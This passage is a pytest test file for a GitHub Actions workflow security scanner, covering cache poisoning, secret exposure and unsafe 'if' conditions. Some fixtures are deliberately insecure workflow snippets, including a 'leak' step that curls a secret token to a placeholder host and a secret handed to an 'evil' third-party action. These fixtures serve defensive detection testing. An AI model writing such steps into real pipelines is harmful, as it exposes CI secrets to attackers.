        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("k", restore_keys=["deps-linux-"])],
                                 job="publish"),
    }
    assert len(_poison_findings(docs)) == 1


def test_cache_poisoning_dynamic_keys():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [_save("${{ github.ref }}")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("${{  github.ref  }}")],
                                 job="publish"),
    }
    assert len(_poison_findings(docs)) == 1
    docs["release.yml"] = _cache_wf({"push": {"tags": ["v*"]}},
                                    [_restore("${{ github.head_ref }}")],
                                    job="publish")
    assert _poison_findings(docs) == []


def test_cache_poisoning_setup_cache_keys():
    def setup(action, cache):
        return {"uses": action, "with": {"cache": cache}}

    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [setup("actions/setup-node@v4", "npm")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [setup("actions/setup-node@v4", "npm")],
                                 job="publish"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "implicit setup-cache key" in findings[0]["evidence"]
    # Different package manager or different setup action cannot be matched.
    for action, cache in (("actions/setup-node@v4", "yarn"),
                          ("actions/setup-python@v5", "npm")):
        docs["release.yml"] = _cache_wf(
            {"push": {"tags": ["v*"]}}, [setup(action, cache)], job="publish")
        assert _poison_findings(docs) == [], (action, cache)


def test_cache_poisoning_setup_without_cache_is_ignored():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [
            {"uses": "actions/setup-node@v4", "with": {"node-version": "20"}}]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [
            {"uses": "actions/setup-node@v4", "with": {"node-version": "20"}}],
            job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_lookup_only_is_not_a_writer():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [
            {"uses": "actions/cache@v4",
             "with": {"path": "~/.npm", "key": KEY, "lookup-only": True}}]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_plain_cache_step_is_a_writer():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [
            {"uses": "actions/cache@v4", "with": {"path": "~/.npm", "key": KEY}}]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert len(_poison_findings(docs)) == 1


def test_cache_poisoning_if_false_steps_skipped():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [{**_save(KEY), "if": "false"}]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [{**_restore(KEY), "if": "${{ false }}"}],
                                 job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_reader_needs_privilege():
    # push to a feature branch, read-only permissions, generic name: the
    # cache read is not in a privileged context.
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf({"push": {"branches": ["feature"]}}, [_restore(KEY)],
                            permissions={"contents": "read"}, name="ci"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_push_to_main_is_privileged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf({"push": {"branches": ["main"]}}, [_restore(KEY)],
                            permissions={"contents": "read"}, name="ci"),
    }
    assert len(_poison_findings(docs)) == 1


def test_cache_poisoning_job_permissions_override_workflow():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf(
            {"workflow_dispatch": {}}, [_restore(KEY)],
            permissions={"contents": "write"},
            job="j", name="ci"),
    }
    docs["ci.yml"]["jobs"]["j"]["permissions"] = {"contents": "read"}
    assert _poison_findings(docs) == []


def test_cache_poisoning_deterministic_ordering():
    docs = {
        "z-writer.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "a-release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                   [_restore(KEY)], job="publish"),
    }
    forward = _poison_findings(docs)
    backward = _poison_findings(dict(reversed(list(docs.items()))))
    assert [(f["id"], f["title"], f["evidence"]) for f in forward] == \
        [(f["id"], f["title"], f["evidence"]) for f in backward]
    assert forward[0]["location"].startswith("a-release.yml::publish")


# ── PW-I5: secrets handling (inherit / overprovisioned / unredacted fromJSON) ─

def _job_wf(job, path="wf.yml"):
    return {path: {"on": "push", "jobs": {"j": job}}}


def _sec_findings(docs):
    return pipewatch._check_secret_exposure(docs)


def test_secrets_inherit_remote_is_high():
    docs = _job_wf({"uses": "octo/shared/.github/workflows/release.yml@v1",
                    "secrets": "inherit"})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    f = findings[0]
    assert f["id"] == "PW-SEC-001"
    assert f["severity"] == "HIGH"
    assert f["category"] == "secret-exposure"
    assert "wf.yml::j" in f["title"]
    assert "j" in f["description"]
    assert "scope=remote" in f["evidence"]
    assert "octo/shared" in f["evidence"]


def test_secrets_inherit_local_is_medium():
    docs = _job_wf({"uses": "./.github/workflows/reusable.yml",
                    "secrets": "inherit"})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "scope=local" in findings[0]["evidence"]
    assert "overprovisioned" in findings[0]["description"]


def test_secrets_inherit_unresolved_callee_is_conservative():
    docs = _job_wf({"uses": "${{ inputs.workflow }}", "secrets": "inherit"})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "scope=remote" in findings[0]["evidence"]


def test_workflow_level_secret_env_flagged():
    docs = {"wf.yml": {
        "on": "push",
        "env": {"TOKEN": "${{ secrets.TOKEN }}"},
        "jobs": {"j": {"steps": [{"run": "echo hi"}]}},
    }}
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "workflow-level env" in findings[0]["title"]
    assert "TOKEN" in findings[0]["evidence"]
    assert findings[0]["location"] == "wf.yml"


def test_job_level_secret_env_flagged():
    docs = _job_wf({"env": {"TOKEN": "${{ secrets.TOKEN }}"}, "steps": []})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "job-level env" in findings[0]["title"]
    assert findings[0]["location"] == "wf.yml::j"


def test_third_party_step_with_secret_env_flagged():
    docs = _job_wf({"steps": [
        {"uses": "some-org/deploy@v1",
         "env": {"TOKEN": "${{ secrets.TOKEN }}"}}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    f = findings[0]
    assert f["severity"] == "MEDIUM"
    assert "third-party action" in f["title"]
    assert "some-org/deploy@v1" in f["evidence"]
    assert f["location"] == "wf.yml::j::step[0]"


def test_docker_image_with_secret_env_is_third_party():
    docs = _job_wf({"steps": [
        {"uses": "docker://alpine:3.19",
         "env": {"TOKEN": "${{ secrets.TOKEN }}"}}]})
    assert len(_sec_findings(docs)) == 1


def test_fromjson_secret_in_run_is_high():
    docs = _job_wf({"steps": [{
        "name": "print config",
        "run": "echo '${{ fromJSON(secrets.CONFIG) }}'"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    f = findings[0]
    assert f["severity"] == "HIGH"
    assert "print config" in f["description"]
    assert "fromJSON secret" in f["evidence"]
    assert "fromJSON(secrets.CONFIG)" in f["evidence"]


def test_fromjson_needs_outputs_in_run_is_medium():
    docs = _job_wf({"steps": [
        {"run": "echo '${{ fromJSON(needs.build.outputs.matrix) }}'"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "fromJSON needs output" in findings[0]["evidence"]


def test_fromjson_into_env_then_run_flagged():
    docs = _job_wf({"steps": [{
        "env": {"CFG": "${{ fromJSON(secrets.CONFIG) }}"},
        "run": "echo $CFG"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "step env CFG" in findings[0]["evidence"]


def test_fromjson_workflow_env_then_run_flagged():
    docs = {"wf.yml": {
        "on": "push",
        "env": {"CFG": "${{ fromJSON(secrets.CONFIG) }}"},
        "jobs": {"j": {"steps": [{"run": "echo ${CFG}"}]}},
    }}
    findings = _sec_findings(docs)
    # One MEDIUM overprovisioning finding for the env scope, one HIGH
    # unredacted-expansion finding for the step that expands it.
    assert [f["severity"] for f in findings] == ["MEDIUM", "HIGH"]
    assert any("workflow env CFG" in f["evidence"] for f in findings)


def test_fromjson_env_not_used_in_run_is_safe():
    docs = _job_wf({"steps": [{
        "env": {"CFG": "${{ fromJSON(secrets.CONFIG) }}"},
        "run": "echo hello"}]})
    assert _sec_findings(docs) == []


def test_fromjson_in_with_is_not_flagged():
    docs = _job_wf({"steps": [{
        "uses": "actions/github-script@v7",
        "with": {"script": "${{ fromJSON(secrets.CONFIG) }}"}}]})
    assert _sec_findings(docs) == []


def test_fromjson_nested_argument_detected():
    docs = _job_wf({"steps": [{
        "run": "echo '${{ fromJSON(format('{0}', secrets.CONFIG)) }}'"}]})
    assert len(_sec_findings(docs)) == 1


def test_direct_secret_in_run_is_high():
    docs = _job_wf({"steps": [{
        "name": "leak",
        "run": "curl -d ${{ secrets.TOKEN }} https://example.invalid"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "direct secret in run" in findings[0]["evidence"]
    assert "leak" in findings[0]["description"]


def test_bracket_secret_access_in_run_flagged():
    docs = _job_wf({"steps": [
        {"run": "echo ${{ secrets['TOKEN'] }}"}]})
    assert len(_sec_findings(docs)) == 1


def test_direct_secret_and_fromjson_merge_into_one_finding():
    docs = _job_wf({"steps": [{
        "run": "echo ${{ secrets.A }} ${{ fromJSON(secrets.B) }}"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "direct secret" in findings[0]["evidence"]
    assert "fromJSON secret" in findings[0]["evidence"]


def test_secret_to_checkout_with_is_safe():
    docs = _job_wf({"steps": [{
        "uses": "actions/checkout@v4",
        "with": {"token": "${{ secrets.GITHUB_TOKEN }}"}}]})
    assert _sec_findings(docs) == []


def test_secret_env_on_first_party_setup_action_is_safe():
    for uses in ("actions/setup-node@v4", "github/codeql-action/init@v3"):
        docs = _job_wf({"steps": [{
            "uses": uses,
            "env": {"TOKEN": "${{ secrets.NPM_TOKEN }}"}}]})
        assert _sec_findings(docs) == [], uses


def test_secret_env_on_local_action_is_safe():
    docs = _job_wf({"steps": [{
        "uses": "./.github/actions/deploy",
        "env": {"TOKEN": "${{ secrets.TOKEN }}"}}]})
    assert _sec_findings(docs) == []


def test_needs_output_without_fromjson_is_safe():
    docs = _job_wf({"steps": [
        {"run": "echo ${{ needs.build.outputs.version }}"}]})
    assert _sec_findings(docs) == []


def test_plain_env_secret_on_run_step_is_safe():
    # Standard masked pattern: env-scoped secret expanded by the shell.
    docs = _job_wf({"steps": [{
        "env": {"TOKEN": "${{ secrets.TOKEN }}"},
        "run": "curl -H \"Authorization: Bearer $TOKEN\" https://example.invalid"}]})
    assert _sec_findings(docs) == []


def test_distinct_run_vector_kept_in_injectable_step():
    # PW-09 owns the tainted TITLE env; the fromJSON in run: is a distinct
    # vector and must still be reported.
    docs = _job_wf({"steps": [{
        "run": "echo $TITLE ${{ fromJSON(secrets.C) }}",
        "env": {"TITLE": "${{ github.event.pull_request.title }}"}}]})
    assert len(pipewatch._check_script_injection(docs)) == 1
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert "fromJSON secret" in findings[0]["evidence"]


def test_distinct_third_party_vector_kept_in_injectable_step():
    # PW-09 owns the tainted TITLE env; the secret TOKEN env handed to a
    # third-party action is a distinct vector and must still be reported.
    docs = _job_wf({"steps": [{
        "uses": "evil/action@v1",
        "env": {"TITLE": "${{ github.event.pull_request.title }}",
                "TOKEN": "${{ secrets.TOKEN }}"}}]})
    assert len(pipewatch._check_script_injection(docs)) == 1
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert "third-party action" in findings[0]["title"]
    assert "TOKEN" in findings[0]["evidence"]


def test_same_expression_is_deduped_with_script_injection():
    # The same expression is both an injection vector and a secret vector:
    # PW-09 owns it and PW-SEC does not repeat it.
    docs = _job_wf({"steps": [{
        "run": "echo ${{ github.event.pull_request.title || secrets.TOKEN }}"}]})
    assert len(pipewatch._check_script_injection(docs)) == 1
    assert _sec_findings(docs) == []


def test_shell_var_refs_computed_once_per_step(monkeypatch):
    # Work counter: run: is scanned once per step, not once per env var.
    calls = []
    original = pipewatch._shell_var_refs

    def counting(text):
        calls.append(len(text))
        return original(text)

    monkeypatch.setattr(pipewatch, "_shell_var_refs", counting)
    env = {f"V{i}": "${{ fromJSON(secrets.C) }}" for i in range(200)}
    docs = _job_wf({"steps": [{"env": env, "run": "echo ${V0}"}]})
    _sec_findings(docs)
    assert len(calls) == 1


@pytest.mark.parametrize("expr", [
    "fromJSON(needs.build.outputs['matrix'])",
    "fromJSON(needs['build'].outputs.matrix)",
    "fromJSON(needs['build'].outputs['matrix'])",
    "fromJSON(needs['build']['outputs']['matrix'])",
])
def test_fromjson_needs_output_bracket_access(expr):
    docs = _job_wf({"steps": [{"run": "echo '${{ " + expr + " }}'"}]})
    findings = _sec_findings(docs)
    assert findings, expr
    assert "fromJSON needs output" in findings[0]["evidence"], expr


@pytest.mark.parametrize("expansion", ["$env:CFG", "%CFG%"])
def test_fromjson_env_reached_via_windows_shell_syntax(expansion):
    docs = _job_wf({"steps": [{
        "env": {"CFG": "${{ fromJSON(secrets.CONFIG) }}"},
        "run": f"echo {expansion}"}]})
    assert len(_sec_findings(docs)) == 1, expansion


def test_fromjson_env_reached_via_env_context_interpolation():
    docs = _job_wf({"steps": [{
        "env": {"CFG": "${{ fromJSON(secrets.CONFIG) }}"},
        "run": "echo ${{ env.CFG }}"}]})
    assert len(_sec_findings(docs)) == 1


def test_direct_secret_stays_high_next_to_fromjson_needs():
    docs = _job_wf({"steps": [{
        "run": "echo ${{ secrets.A || fromJSON(needs.b.outputs.c) }}"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "direct secret" in findings[0]["evidence"]
    assert "fromJSON needs output" in findings[0]["evidence"]


def test_non_string_env_value_shadows_outer_secret():
    docs = {"wf.yml": {
        "on": "push",
        "env": {"CFG": "${{ fromJSON(secrets.CONFIG) }}"},
        "jobs": {"j": {"steps": [
            {"env": {"CFG": 123}, "run": "echo $CFG"}]}},
    }}
    findings = _sec_findings(docs)
    # Only the workflow-level overprovisioning finding; the step's non-string
    # override shadows CFG, so no unredacted-expansion finding.
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "workflow-level env" in findings[0]["title"]


def test_quoted_expression_close_is_not_truncated():
    docs = _job_wf({"steps": [{
        "run": "echo '${{ format('}}', secrets.X) }}'"}]})
    findings = _sec_findings(docs)
    assert len(findings) == 1
    assert "secrets.X" in findings[0]["evidence"]


def test_secret_exposure_findings_cap():
    cap = pipewatch._MAX_SECRET_FINDINGS
    jobs = {f"j{i:03d}": {"uses": "octo/wf@v1", "secrets": "inherit"}
            for i in range(cap + 1)}
    findings = _sec_findings({"wf.yml": {"on": "push", "jobs": jobs}})
    assert len(findings) == cap
    assert f"finding cap {cap}" in findings[-1]["evidence"]


def test_secret_exposure_deterministic_ordering():
    docs = {
        "z.yml": {"on": "push", "jobs": {
            "b": {"steps": [{"run": "echo ${{ secrets.Z }}"}]},
            "a": {"uses": "octo/wf@v1", "secrets": "inherit"}}},
        "a.yml": {"on": "push", "env": {"T": "${{ secrets.T }}"},
                  "jobs": {}},
    }
    forward = _sec_findings(docs)
    backward = _sec_findings(dict(reversed(list(docs.items()))))
    assert [(f["id"], f["title"], f["evidence"]) for f in forward] == \
        [(f["id"], f["title"], f["evidence"]) for f in backward]
    assert [f["id"] for f in forward] == [
        f"PW-SEC-{i:03d}" for i in range(1, len(forward) + 1)]
    assert forward[0]["location"] == "a.yml"


def test_secret_exposure_hostile_scalar_is_bounded():
    run = "echo " + "${{ " + "fromJSON(" * 5000 + "}}"
    docs = _job_wf({"steps": [{"run": run}]})
    assert _sec_findings(docs) == []


# ── PW-I6: unsound conditions (contains / ternary / always / ==) ────────────

def _cond_wf(steps, *, on="push", job_extra=None, permissions=None,
             env=None, path="wf.yml"):
    job = {"runs-on": "ubuntu-latest", "steps": steps}
    if job_extra:
        job.update(job_extra)
    doc = {"on": on, "jobs": {"j": job}}
    if permissions is not None:
        doc["permissions"] = permissions
    if env is not None:
        doc["env"] = env
    return {path: doc}


def _cond_findings(steps, **kw):
    return pipewatch._check_unsound_conditions(_cond_wf(steps, **kw))


def test_contains_over_untrusted_context_gating_privileged_step_is_high():
    findings = _cond_findings([{
        "if": "contains(github.head_ref, 'release')",
        "uses": "softprops/action-gh-release@v1"}])
    assert len(findings) == 1
    f = findings[0]
    assert f["id"] == "PW-COND-001"
    assert f["severity"] == "HIGH"
    assert f["category"] == "script-injection"
    assert f["location"] == "wf.yml::j::step[0]"
    assert "substring:github.head_ref" in f["evidence"]
    assert "privileged=[" in f["evidence"]
    assert "contains" in f["description"]


def test_contains_unprivileged_is_medium():
    findings = _cond_findings([{
        "if": "contains(github.head_ref, 'release')", "run": "echo hi"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "privileged=[" not in findings[0]["evidence"]


def test_starts_with_inputs_on_privileged_job_is_high():
    docs = {"wf.yml": {
        "on": "workflow_dispatch",
        "permissions": {"contents": "write"},
        "jobs": {"j": {"if": "startsWith(inputs.version, 'v')", "steps": []}},
    }}
    findings = pipewatch._check_unsound_conditions(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert findings[0]["location"] == "wf.yml::j"
    assert "substring:inputs.version" in findings[0]["evidence"]


def test_ends_with_event_context_flagged():
    findings = _cond_findings([{
        "if": "endsWith(github.event.pull_request.title, '!')",
        "run": "echo hi"}])
    assert len(findings) == 1
    assert "substring:github.event.pull_request.title" in findings[0]["evidence"]


def test_contains_static_value_not_flagged():
    assert _cond_findings([{
        "if": "contains('release-notes', 'release')", "run": "echo hi"}]) == []


def test_starts_with_static_value_not_flagged():
    for cond in ("startsWith('release-1.2', 'release')",
                 "startsWith(github.ref, 'refs/tags/')"):
        assert _cond_findings([{"if": cond, "run": "echo hi"}]) == [], cond


def test_safe_ref_check_with_environment_not_flagged():
    docs = _cond_wf([{"run": "echo hi"}], job_extra={
        "if": "github.ref == 'refs/heads/main'", "environment": "production"})
    assert pipewatch._check_unsound_conditions(docs) == []


def test_equality_head_ref_gating_privileged_step_is_medium():
    findings = _cond_findings([{
        "if": "github.head_ref == 'main'", "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "equality:github.head_ref" in findings[0]["evidence"]


def test_equality_unprivileged_not_flagged():
    assert _cond_findings([{
        "if": "github.head_ref == 'main'", "run": "echo hi"}]) == []


def test_equality_environment_gated_job_not_flagged():
    docs = _cond_wf([{"run": "echo hi"}], permissions={"contents": "write"},
                    job_extra={"if": "github.head_ref == 'main'",
                               "environment": "production"})
    assert pipewatch._check_unsound_conditions(docs) == []


def test_ternary_in_if_is_medium():
    findings = _cond_findings([{
        "if": "github.event_name == 'push' && github.ref == 'refs/heads/main' "
              "|| github.ref == 'refs/heads/dev'",
        "run": "echo hi"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "ternary" in findings[0]["evidence"]


def test_parenthesized_ternary_not_flagged():
    assert _cond_findings([{
        "if": "(github.event_name == 'push' && github.ref == 'refs/heads/main') "
              "|| github.ref == 'refs/heads/dev'",
        "run": "echo hi"}]) == []


def test_always_with_secrets_is_medium():
    findings = _cond_findings([{
        "if": "always()", "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "MEDIUM"
    assert "always" in findings[0]["evidence"]
    assert "uses secrets" in findings[0]["description"]


def test_always_without_secrets_or_upload_not_flagged():
    assert _cond_findings([{"if": "always()", "run": "echo hi"}]) == []


def test_always_with_artifact_upload_is_medium():
    findings = _cond_findings([{
        "if": "always()", "uses": "actions/upload-artifact@v4",
        "with": {"path": "out"}}])
    assert len(findings) == 1
    assert "uploads artifacts" in findings[0]["description"]


def test_negated_cancelled_with_secrets_is_medium():
    findings = _cond_findings([{
        "if": "${{ !cancelled() }}", "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1
    assert "!cancelled()" in findings[0]["description"]


def test_one_finding_per_condition_with_merged_reasons():
    findings = _cond_findings([{
        "if": "contains(github.head_ref, 'release') "
              "&& github.head_ref == 'release' || always()",
        "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1
    f = findings[0]
    assert f["severity"] == "HIGH"
    for reason in ("substring:github.head_ref", "equality:github.head_ref",
                   "ternary", "always"):
        assert reason in f["evidence"], reason


def test_same_vector_is_not_repeated_across_rules():
    findings = _cond_findings([{
        "if": "contains(github.head_ref, 'a') "
              "&& contains(github.head_ref, 'b')",
        "run": "echo hi"}])
    assert len(findings) == 1
    assert findings[0]["evidence"].count("substring:github.head_ref") == 1


def test_condition_findings_do_not_duplicate_pw09_or_pwi5_facts():
    # One step, three distinct sinks: run: injection (PW-09), a direct secret
    # in run: (PW-I5) and always() on a secrets step (PW-COND). Each family
    # reports its own fact exactly once.
    docs = _cond_wf([{
        "if": "always()",
        "run": "echo ${{ github.head_ref }} ${{ secrets.X }}"}])
    assert len(pipewatch._check_script_injection(docs)) == 1
    assert len(pipewatch._check_secret_exposure(docs)) == 1
    cond = pipewatch._check_unsound_conditions(docs)
    assert len(cond) == 1
    assert "always" in cond[0]["evidence"]


def test_job_and_step_conditions_are_separate_findings():
    docs = _cond_wf([{
        "if": "contains(github.head_ref, 'x')", "run": "echo hi"}],
        job_extra={"if": "contains(inputs.version, 'x')"})
    findings = pipewatch._check_unsound_conditions(docs)
    assert [f["location"] for f in findings] == ["wf.yml::j",
                                                "wf.yml::j::step[0]"]
    assert [f["id"] for f in findings] == ["PW-COND-001", "PW-COND-002"]


def test_wrapped_expression_syntax_is_unwrapped():
    findings = _cond_findings([{
        "if": "${{ contains(github.event.issue.title, 'deploy') }}",
        "run": "echo hi"}])
    assert len(findings) == 1
    assert findings[0]["evidence"].startswith(
        "condition=${{ contains(github.event.issue.title, 'deploy') }}")


def test_env_value_ternary_with_secret_flagged():
    findings = _cond_findings([{
        "run": "echo hi",
        "env": {"TOKEN": "${{ inputs.prod && secrets.PROD || secrets.DEV }}"}}])
    assert len(findings) == 1
    assert "ternary-value:step env TOKEN" in findings[0]["evidence"]


def test_env_value_ternary_without_secret_or_untrusted_not_flagged():
    assert _cond_findings([{
        "run": "echo hi",
        "env": {"X": "${{ matrix.os && 'a' || 'b' }}"}}]) == []


def test_condition_findings_cap():
    cap = pipewatch._MAX_CONDITION_FINDINGS
    steps = [{"if": f"contains(github.head_ref, 'x{i}')", "run": "echo"}
             for i in range(cap + 1)]
    findings = _cond_findings(steps)
    assert len(findings) == cap
    assert f"finding cap {cap}" in findings[-1]["evidence"]


def test_condition_deterministic_ordering():
    docs = {
        "z.yml": _cond_wf([{"if": "contains(github.head_ref, 'z')",
                            "run": "echo"}], path="z.yml")["z.yml"],
        "a.yml": _cond_wf([{"if": "contains(github.head_ref, 'a')",
                            "run": "echo"}], path="a.yml")["a.yml"],
    }
    forward = pipewatch._check_unsound_conditions(docs)
    backward = pipewatch._check_unsound_conditions(
        dict(reversed(list(docs.items()))))
    assert [(f["id"], f["title"], f["evidence"]) for f in forward] == \
        [(f["id"], f["title"], f["evidence"]) for f in backward]
    assert [f["id"] for f in forward] == [
        f"PW-COND-{i:03d}" for i in range(1, len(forward) + 1)]
    assert forward[0]["location"].startswith("a.yml")


def test_condition_hostile_scalar_is_bounded():
    hostile = "contains(" * 400 + "github.head_ref" + ") && a || b" * 300
    findings = _cond_findings([{"if": hostile, "run": "echo"}])
    assert len(findings) == 1
    assert len(findings[0]["evidence"]) < 1000


# ── PW-I6 review follow-up ──────────────────────────────────────────────────

@pytest.mark.parametrize("cond, ctx", [
    ("contains(github['head_ref'], 'release')", "github.head_ref"),
    ("startsWith(github['ref_name'], 'v')", "github.ref_name"),
    ("contains(github['event']['issue']['title'], 'x')",
     "github.event.issue.title"),
    ("contains(inputs['version'], 'prod')", "inputs.version"),
])
def test_bracket_context_spellings_are_normalized(cond, ctx):
    findings = _cond_findings(
        [{"if": cond, "run": "echo ${{ secrets.X }}"}],
        permissions={"contents": "write"})
    assert len(findings) == 1, cond
    assert findings[0]["severity"] == "HIGH", cond
    assert f"substring:{ctx}" in findings[0]["evidence"], cond


def test_ref_name_is_untrusted():
    findings = _cond_findings([{
        "if": "startsWith(github.ref_name, 'v')",
        "uses": "softprops/action-gh-release@v1"}])
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "substring:github.ref_name" in findings[0]["evidence"]


def test_environment_alone_makes_a_condition_privileged():
    findings = _cond_findings(
        [{"if": "contains(github.head_ref, 'x')", "run": "echo hi"}],
        job_extra={"environment": "production"})
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "environment-gated job" in findings[0]["evidence"]


def test_release_trigger_makes_a_condition_privileged():
    findings = _cond_findings(
        [{"if": "contains(github.head_ref, 'x')", "run": "echo hi"}],
        on="release")
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "release trigger" in findings[0]["evidence"]


def test_tag_push_makes_a_condition_privileged():
    findings = _cond_findings(
        [{"if": "contains(github.head_ref, 'x')", "run": "echo hi"}],
        on={"push": {"tags": ["v*"]}})
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "tag push trigger" in findings[0]["evidence"]


def test_job_name_heuristic_makes_a_condition_privileged():
    docs = {"wf.yml": {"on": "push", "jobs": {"deploy": {
        "runs-on": "ubuntu-latest",
        "steps": [{"if": "contains(github.head_ref, 'x')", "run": "echo"}]}}}}
    findings = pipewatch._check_unsound_conditions(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "release/publish/deploy-like name: deploy" in findings[0]["evidence"]


def test_workflow_name_heuristic_makes_a_condition_privileged():
    docs = {"wf.yml": {"name": "Release pipeline", "on": "push", "jobs": {"j": {
        "runs-on": "ubuntu-latest",
        "steps": [{"if": "contains(github.head_ref, 'x')", "run": "echo"}]}}}}
    findings = pipewatch._check_unsound_conditions(docs)
    assert len(findings) == 1
    assert findings[0]["severity"] == "HIGH"
    assert "release/publish/deploy-like name: Release pipeline" in findings[0]["evidence"]


def test_workflow_env_ternary_collected():
    findings = _cond_findings([{"run": "echo hi"}], env={
        "A": "${{ inputs.x && secrets.PROD || 'dev' }}"})
    assert len(findings) == 1
    assert findings[0]["location"] == "wf.yml"
    assert "ternary-value:workflow env A" in findings[0]["evidence"]


def test_job_env_ternary_collected():
    findings = _cond_findings(
        [{"run": "echo hi"}],
        job_extra={"env": {"B": "${{ inputs.flag && secrets.A || secrets.B }}"}})
    assert len(findings) == 1
    assert findings[0]["location"] == "wf.yml::j"
    assert "ternary-value:job env B" in findings[0]["evidence"]


def test_step_with_ternary_collected():
    findings = _cond_findings([{
        "run": "echo hi",
        "with": {"x": "${{ inputs.x && 'a' || secrets.B }}"}}])
    assert len(findings) == 1
    assert "ternary-value:step with x" in findings[0]["evidence"]


def test_reusable_job_with_and_secrets_ternaries_collected():
    for field in ("with", "secrets"):
        docs = {"wf.yml": {"on": "push", "jobs": {"call": {
            "uses": "./.github/workflows/reusable.yml",
            field: {"A": "${{ inputs.p && secrets.A || secrets.B }}"}}}}}
        findings = pipewatch._check_unsound_conditions(docs)
        assert len(findings) == 1, field
        assert f"ternary-value:job {field} A" in findings[0]["evidence"], field


def test_non_ternary_boolean_shapes_not_flagged():
    # `a || b && c || d` is ((a || (b && c)) || d): the && is not the final
    # ||'s left operand. An all-literal expression selects no runtime value.
    for cond in ("a || b && c || d", "'x' && 'y' || 'z'"):
        assert _cond_findings([{"if": cond, "run": "echo hi"}]) == [], cond


def test_quoted_context_name_is_not_a_reason():
    findings = _cond_findings([{
        "if": "contains('github.event.issue.title', github.head_ref)",
        "run": "echo hi"}])
    assert len(findings) == 1
    assert "substring:github.head_ref" in findings[0]["evidence"]
    assert "substring:github.event.issue.title" not in findings[0]["evidence"]


def test_non_dict_documents_are_ignored():
    assert pipewatch._check_unsound_conditions({"wf.yml": "scalar"}) == []
    assert pipewatch._check_unsound_conditions({"wf.yml": None}) == []


def test_long_job_name_is_bounded():
    long_name = "deploy" + "x" * 100_000
    docs = {"wf.yml": {"on": "push", "jobs": {long_name: {
        "runs-on": "ubuntu-latest",
        "steps": [{"if": "contains(github.head_ref, 'x')", "run": "echo"}]}}}}
    findings = pipewatch._check_unsound_conditions(docs)
    assert len(findings) == 1
    assert len(findings[0]["title"]) < 300
    assert len(findings[0]["evidence"]) < 500


@pytest.mark.parametrize("cond, flagged", [
    ("always() == false", False),
    ("cancelled()", False),
    ("cancelled() == false", True),
    ("cancelled() != true", True),
    ("!cancelled()", True),
    ("always()", True),
    ("true", True),
])
def test_after_failure_condition_forms(cond, flagged):
    findings = _cond_findings([{
        "if": cond, "run": "echo ${{ secrets.X }}"}])
    assert bool(findings) is flagged, cond


def test_after_failure_unknown_with_status_is_flagged():
    # always() && <runtime context> can still run after a failure.
    findings = _cond_findings([{
        "if": "always() && github.ref == 'refs/heads/main'",
        "run": "echo ${{ secrets.X }}"}])
    assert len(findings) == 1


def test_static_help_lists_the_condition_check():
    from conftest import run_cli
    res = run_cli("static", "--help")
    assert res.returncode == 0
